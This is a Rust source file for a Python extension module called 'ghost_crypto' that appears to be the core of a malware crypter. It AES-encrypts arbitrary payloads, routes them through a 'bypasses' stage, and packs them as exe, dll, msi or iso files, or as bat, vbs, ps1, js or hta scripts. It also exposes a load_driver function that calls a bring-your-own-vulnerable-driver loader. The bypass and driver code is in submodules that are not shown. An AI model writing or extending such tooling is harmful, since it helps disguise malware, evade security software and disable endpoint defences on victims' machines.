use pyo3::prelude::*;
use aes::Aes256;
use cbc::{Decryptor, Encryptor, block_modes::BlockMode};
use sha2::{Sha256, Digest};
use uuid::Uuid;
use rand::Rng;
use std::io::Write;

mod bypasses;
mod packer;
mod formats;
mod driver;
mod utils;

#[pyfunction]
fn build_uuid() -> String {
    Uuid::new_v4().to_string()
}

#[pyfunction]
fn generate_key() -> String {
    let key: [u8; 32] = rand::thread_rng().gen();
    hex::encode(key)
}

#[pyfunction]
fn hash_payload(data: Vec<u8>) -> String {
    let mut hasher = Sha256::new();
    hasher.update(&data);
    format!("{:x}", hasher.finalize())
}

#[pyfunction]
fn encrypt_payload(data: Vec<u8>, key_hex: &str) -> PyResult<Vec<u8>> {
    let key = hex::decode(key_hex).unwrap();
    if key.len() != 32 {
        return Err(PyErr::new::<pyo3::exceptions::PyValueError, _>("Key must be 32 bytes"));
    }
    
    let iv: [u8; 16] = rand::thread_rng().gen();
    let mut encryptor = Encryptor::<Aes256>::new_from_slices(&key, &iv).unwrap();
    let mut ciphertext = encryptor.encrypt_vec(&data);
    ciphertext.splice(0..0, iv);
    Ok(ciphertext)
}

#[pyfunction]
fn decrypt_payload(data: Vec<u8>, key_hex: &str) -> PyResult<Vec<u8>> {
    let key = hex::decode(key_hex).unwrap();
    let iv = &data[0..16];
    let ciphertext = &data[16..];
    
    let decryptor = Decryptor::<Aes256>::new_from_slices(&key, iv).unwrap();
    let plaintext = decryptor.decrypt_vec(ciphertext).unwrap();
    Ok(plaintext)
}

#[pyfunction]
fn run_protector(payload: Vec<u8>, config: &str) -> PyResult<Vec<u8>> {
    let opt: serde_json::Value = serde_json::from_str(config).unwrap();
    let bypass_opts = opt["bypasses"].clone();
    let format_opts = opt["format"].clone();
    
    let p1 = bypasses::apply_all(payload, &bypass_opts)?;
    
    let p2 = match format_opts.as_str() {
        Some("exe") => packer::pack_exe(p1.clone()),
        Some("dll") => packer::pack_dll(p1.clone()),
        Some("msi") => packer::pack_msi(p1.clone()),
        Some("iso") => packer::pack_iso(p1.clone()),
        _ => Ok(p1)
    }?;
    
    match format_opts.as_str() {
        Some("bat") | Some("vbs") | Some("ps1") | Some("js") | Some("hta") => {
            let script = formats::wrap(p2, &format_opts)?;
            Ok(script.into_bytes())
        },
        _ => Ok(p2)
    }
}

#[pyfunction]
fn load_driver(path: &str) -> bool {
    driver::load_byovd(path)
}

#[pymodule]
fn ghost_crypto(_py: Python, m: &PyModule) -> PyResult<()> {
    m.add_function(wrap_pyfunction!(build_uuid, m)?)?;
    m.add_function(wrap_pyfunction!(generate_key, m)?)?;
    m.add_function(wrap_pyfunction!(hash_payload, m)?)?;
    m.add_function(wrap_pyfunction!(encrypt_payload, m)?)?;
    m.add_function(wrap_pyfunction!(decrypt_payload, m)?)?;
    m.add_function(wrap_pyfunction!(run_protector, m)?)?;
    m.add_function(wrap_pyfunction!(load_driver, m)?)?;
    Ok(())
}
